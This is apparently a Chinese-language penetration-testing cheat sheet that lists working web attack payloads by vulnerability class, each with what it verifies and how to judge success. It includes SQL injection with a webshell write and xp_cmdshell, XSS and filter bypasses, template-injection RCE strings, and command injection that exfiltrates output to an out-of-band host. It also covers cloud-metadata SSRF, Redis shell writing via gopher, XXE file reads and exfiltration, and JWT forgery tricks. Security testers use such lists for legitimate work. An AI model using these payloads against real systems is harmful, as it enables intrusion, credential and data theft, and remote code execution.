# payload 形态库 · 按漏洞类别

> **不绑任何产品**。这里只有"语法层面成立的形态"，不随厂商版本失效。
> 每条给：**形态 → 用来验证什么 → 判据**。占位符：`<OOB>` 自建外带域，`<TARGET>` 目标。
> 起手先判断"回显类型"，再选形态：**有报错 → 报错；无报错有差异 → 布尔；无差异只差时间 → 时间；能出网 → OOB**。

---

## 一、SQL 注入

### 1.1 探测（先判断在不在）

| 形态 | 验证 | 判据 |
|---|---|---|
| `'` / `"` / `')` / `'))` | 是否拼接 | 500/报错/页面结构变化；闭合层级要试到报错才知几层包裹 |
| `' AND 1=1--` vs `' AND 1=2--` | 布尔差异 | 两次回包长度/内容不同 |
| `' AND SLEEP(4)--` | 时间盲 | 响应延迟 ≥4s（先测基线，防抖动） |
| `1' AND '1'='1` | 字符型闭合 | 同上 |
| `\` / `%bf%27` | 宽字节（GBK） | 转义被吃掉后闭合成功 |

### 1.2 报错注入（最快，直接回显）

| 形态 | 适用 | 判据 |
|---|---|---|
| `' AND extractvalue(1,concat(0x7e,(select version())))--` | MySQL | 报错里带 `~5.7.x` |
| `' AND updatexml(1,concat(0x7e,(select user())),1)--` | MySQL | 同上 |
| `' AND (select 1 from(select count(*),concat((select version()),floor(rand(0)*2))x from information_schema.tables group by x)a)--` | MySQL | 主键重复报错带版本 |
| `' AND 1=cast((select version()) as int)--` | PostgreSQL | 类型转换报错 |
| `' AND 1=utl_inaddr.get_host_address((select user from dual))--` | Oracle | ORA- 报错带值 |
| `' AND 1=convert(int,(select @@version))--` | MSSQL | 转换失败报错 |

### 1.3 联合查询（有回显位时）

| 形态 | 用途 |
|---|---|
| `ORDER BY N--` 递增到报错 | 探列数 |
| `UNION SELECT 1,2,3--` | 找回显位 |
| `UNION SELECT 1,concat(user(),0x7c,database()),3--` | 一次取多值（`0x7c` 是 `|` 分隔符） |
| `UNION SELECT NULL,NULL--` | 类型无关，防类型错 |

### 1.4 布尔盲注（无回显有差异）

| 形态 | 用途 |
|---|---|
| `' AND SUBSTR((select user()),1,1)='r'--` | 逐字符 |
| `' AND ASCII(SUBSTR((select database()),1,1))>100--` | 二分 |
| `' AND (select count(*) from information_schema.tables)>10--` | 探结构 |
| `' AND LENGTH((select user()))>3--` | 探长度 |

### 1.5 时间盲注（无回显无差异）

| 形态 | 适用 |
|---|---|
| `' AND SLEEP(4)--` | MySQL |
| `' AND BENCHMARK(5000000,MD5(1))--` | MySQL（CPU 型） |
| `'; WAITFOR DELAY '0:0:4'--` | MSSQL |
| `' AND 1=(select 1 from pg_sleep(4))--` | PostgreSQL |
| `' AND 1=dbms_pipe.receive_message(('a'),4)--` | Oracle |

### 1.6 堆叠与写文件

| 形态 | 用途 | 前提 |
|---|---|---|
| `'; SELECT ...--` | 堆叠多语句 | 驱动允许多语句（MySQL 需 `allowMultiQueries`） |
| `' UNION SELECT '<?php eval($_POST[1]);?>' INTO OUTFILE '/var/www/x.php'--` | 写 webshell | `FILE` 权限 + `secure_file_priv` 空 + 目录可写 |
| `'; EXEC xp_cmdshell 'whoami'--` | MSSQL 命令 | `xp_cmdshell` 开启 |

### 1.7 绕 WAF

| 形态 | 绕过点 |
|---|---|
| `/*!50000UNION*/ /*!50000SELECT*/` | 内联注释（MySQL 版本注释可执行） |
| `UN/**/ION SE/**/LECT` | 注释切词 |
| `%55NION %53ELECT` | URL 编码关键字 |
| `UNION%0aSELECT` / `UNION%09SELECT` | 换行/制表符替代空格 |
| `' AND 1=1#` 代替 `-- ` | `#` 不需尾空格 |
| `SUBSTRB(x,1,1)` / `MID()` / `ORD()` | 换函数名避关键字 |
| `CASE WHEN ... THEN 1 ELSE 0 END` | 替代 `AND` 布尔 |
| `+` 代替空格（URL 中） | 部分解析器差异 |

---

## 二、XSS

### 2.1 反射型基础形态

| 形态 | 上下文 |
|---|---|
| `<script>alert(1)</script>` | HTML 正文 |
| `<img src=x onerror=alert(1)>` | 属性被过滤时的替代 |
| `<svg onload=alert(1)>` | 过滤 `<img>` 时 |
| `<body onload=alert(1)>` | 需注入到 body 前 |
| `javascript:alert(1)` | `href`/`src` 属性内 |
| `" onmouseover="alert(1)` | 双引号属性内闭合 |
| `' onfocus='alert(1)' autofocus='` | 单引号属性内 + 自动聚焦触发 |

### 2.2 绕过过滤

| 形态 | 绕过点 |
|---|---|
| `<img src=x onerror=alert(1)>` | 黑名单只挡 `<script>` |
| `<IMG SRC=x ONERROR=alert(1)>` | 大小写 |
| `<script src=//<OOB>/x.js>` | 外链绕过长度限制 |
| `<scr<script>ipt>alert(1)</scr</script>ipt>` | 嵌套剥离（只删一次时复活） |
| `<svg><script>alert&#40;1&#41;</script>` | HTML 实体编码括号 |
| `\u003cscript\u003e` | JS 上下文里 Unicode 转义 |
| `<a href="data:text/html;base64,...">` | data URI |
| `<iframe srcdoc="<script>alert(1)</script>">` | srcdoc 属性 |

### 2.3 上下文判断（决定了能不能成）

| 上下文 | 需要的闭合 |
|---|---|
| HTML 正文 | 直接标签 |
| 双引号属性 `<input value="X">` | `" onX=...` 或 `"><script>` |
| 单引号属性 | `' onX='...` |
| `href`/`src` | `javascript:` 或 `data:` |
| `<script>var a='X'</script>` | `';alert(1)//` |
| JSON 内 | `"};alert(1)//` 或 `\u003c` |

---

## 三、SSTI（模板注入）

| 引擎 | 探测 | 利用 |
|---|---|---|
| Jinja2 (Python) | `{{7*7}}` → 49 | `{{''.__class__.__mro__[1].__subclasses__()}}` 找 `os` |
| Twig (PHP) | `{{7*7}}` → 49 | `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}` |
| Freemarker (Java) | `${7*7}` → 49 | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| Velocity (Java) | `#set($x=7*7)$x` → 49 | `#set($e="e")$e.getClass()...` |
| Thymeleaf (Java) | `[[${7*7}]]` → 49 | `__${T(java.lang.Runtime).getRuntime().exec("id")}__::x` |
| Smarty (PHP) | `{7*7}` → 49 | `{system('id')}` |
| ERB (Ruby) | `<%= 7*7 %>` → 49 | `<%= system('id') %>` |
| EJS/Handlebars (Node) | `<%= 7*7 %>` | `process.mainModule.require('child_process')` |

**判据**：`7*7` 回 `49` 而不是原样 `{{7*7}}`。**注意**：49 只证明"表达式被执行"，不等于能 RCE——各引擎沙箱差异大，沙箱内执行也算洞但等级不同。

---

## 四、命令注入

| 形态 | 说明 |
|---|---|
| `;id` / `|id` / `||id` / `&id` / `&&id` | Linux 分隔符，逐个试（过滤不同） |
| `` `id` `` / `$(id)` | 命令替换 |
| `%0aid` / `%0did` | 换行/回车注入（URL 编码） |
| `;id%00` | 空字节截断（老 PHP） |
| `;sleep 5` / `;ping -c 5 <OOB>` | 无回显时用时间/OOB |
| `;curl <OOB>/$(whoami)` | 无回显外带 |
| `;cat${IFS}/etc/passwd` | `${IFS}` 代替空格 |
| `;c\at /etc/passwd` | 反斜杠拆关键字 |
| `;cat /etc/passwd|base64` | 编码输出避关键字过滤 |
| Windows：`&whoami` / `|whoami` / `%0awhoami` | cmd 分隔符 |
| Windows：`& powershell -c "..."` | 转 PowerShell |

---

## 五、反序列化

### 5.1 Java

| 形态 | 要点 |
|---|---|
| `rO0AB...`（base64） | Java 序列化流头 `AC ED 00 05` 的 base64 |
| `a:4:{...}`（PHP） | PHP 序列化 |
| 探测：把参数改成 `rO0AB` + 非法字节 | 看是否抛 `StreamCorruptedException`（说明在反序列化） |
| Gadget 链 | `CommonsCollections` / `Fastjson @type` / `JNDI` |
| `@type` + JSON | Fastjson：`{"@type":"java.lang.AutoCloseable"` 报错即触发解析 |
| JNDI：`ldap://<OOB>/a` | 需要目标能出网 + JDK 版本允许（8u191+ 需本地 gadget） |

### 5.2 PHP

| 形态 | 要点 |
|---|---|
| `O:8:"stdClass":0:{}` | 对象注入 |
| `__wakeup` / `__destruct` / `__toString` | 魔术方法触发点 |
| `phar://` | 反序列化伪装成文件操作 |
| `a:2:{i:0;s:1:"a";i:1;s:1:"b";}` | 数组 |

### 5.3 Python

| 形态 | 要点 |
|---|---|
| `cos\nsystem\n(S'id'\ntR.` | pickle 经典 RCE |
| `!!python/object/apply:os.system ["id"]` | YAML |
| `__reduce__` | pickle gadget |

### 5.4 .NET

| 形态 | 要点 |
|---|---|
| `AAEAAAD/////` | BinaryFormatter base64 头 |
| `ObjectStateFormatter` / `LosFormatter` | ViewState 反序列化 |
| `TypeConfuseDelegate` | gadget |

---

## 六、路径穿越

| 形态 | 绕过点 |
|---|---|
| `../../etc/passwd` | 基础 |
| `..%2f..%2fetc/passwd` | URL 编码斜杠 |
| `..%252f` | 双重编码 |
| `....//` | 过滤 `../` 后拼接复活 |
| `..%c0%af` / `..%c1%9c` | 超长 UTF-8 编码（IIS） |
| `/etc/passwd%00.jpg` | 空字节截断后缀 |
| `/etc/passwd%00.png` | 同上 |
| `..\..\windows\win.ini` | Windows 反斜杠 |
| `/var/www/../../etc/passwd` | 绝对路径 + 穿越 |
| `file:///etc/passwd` | 协议包装器 |

---

## 七、SSRF

| 形态 | 用途 |
|---|---|
| `http://127.0.0.1:6379/` | 探内网端口 |
| `http://169.254.169.254/latest/meta-data/` | 云元数据（AWS） |
| `http://100.100.100.200/latest/meta-data/` | 阿里云 |
| `http://metadata.tencentyun.com/latest/meta-data/` | 腾讯云 |
| `file:///etc/passwd` | 本地文件（PHP/Java 常见） |
| `dict://127.0.0.1:6379/info` | Redis 未授权 |
| `gopher://127.0.0.1:6379/_...` | 构造任意 TCP（Redis 写 shell） |
| `http://<OOB>/x` | 盲 SSRF 确认出网 |
| `http://127.0.0.1:22` + 时间差 | 端口扫描（开/关响应时间不同） |
| `http://[::1]:80/` | IPv6 回环绕黑名单 |
| `http://2130706433/` | 十进制 IP（`127.0.0.1`） |
| `http://0x7f000001/` | 十六进制 IP |
| `http://127.0.0.1.nip.io/` | 域名解析到内网 |
| `http://target@127.0.0.1/` | URL 用户信息混淆 |
| `http://127.0.0.1#@evil.com/` | Fragment 混淆 |

---

## 八、文件上传绕过

| 形态 | 绕过点 |
|---|---|
| `x.php.jpg` | 双扩展名（看是否按最后一段解析） |
| `x.jpg.php` | 反向双扩展 |
| `x.php%00.jpg` | 空字节 |
| `x.phP` / `x.Php5` / `x.phtml` | 大小写/别名扩展 |
| `x.php.` / `x.php ` (尾空格/点) | Windows 会去掉尾点空格 |
| `.htaccess` / `web.config` | 改解析规则 |
| `x.jsp;.jpg` | 分号截断（IIS/Java） |
| Content-Type 改 `image/jpeg` | 只校验 MIME |
| 图片马（GIF89a 头 + PHP） | 只校验文件头 |
| 压缩包内路径 `../../x.php` | 解压穿越（Zip Slip） |
| SVG 内嵌 `<script>` | SVG 当图片上传 → XSS |

**判据**：上传成功不等于洞。必须证明**能执行或能读回可控内容**（`src-value` §2.3）。落到不可解析目录、只回显、只改名，都是假点。

---

## 九、XXE

| 形态 | 用途 |
|---|---|
| `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>` | 读文件 |
| `<!ENTITY e SYSTEM "http://<OOB>/x">` | 盲 XXE 确认 |
| `<!ENTITY % p SYSTEM "http://<OOB>/x.dtd">%p;` | 参数实体（外带数据） |
| `<!DOCTYPE x [<!ENTITY e SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>` | PHP 过滤器读源码 |
| `<!ENTITY e SYSTEM "expect://id">` | expect 扩展 RCE |
| SVG/DOCX/XLSX 内嵌 DTD | 文件上传入口触发 |

---

## 十、JWT / 签名

| 形态 | 用途 |
|---|---|
| `{"alg":"none"}` + 空签名 | 算法置空 |
| `HS256` 用公钥当密钥签 | 算法混淆（RS→HS） |
| `kid` 改成 `../../dev/null` | 路径穿越读空密钥 |
| `kid` 改成 SQL 注入 | 密钥查询注入 |
| `jku`/`x5u` 指向自建 | 密钥地址可控 |
| 删 `sign` 参数 | 看是否强校验 |
| 改 payload 不重签 | 看是否真验签 |
| `exp` 改到 2099 | 过期不校验 |

---

## 用法

1. **先定上下文**（HTML 属性？SQL 拼接？命令拼接？），再选形态。形态对不上上下文，打了也是白打。
2. **一次只改一个变量**，否则回包变化说不清是谁造成的。
3. **判据看回包**，不看"我猜它应该成功"：注入看数据/报错，XSS 看 DOM 执行，SSRF 看 OOB 或内网响应，上传看能否执行。
4. 真确认形态不是洞 → 写进 `语料库/negatives.jsonl` 当负例，别重复试。
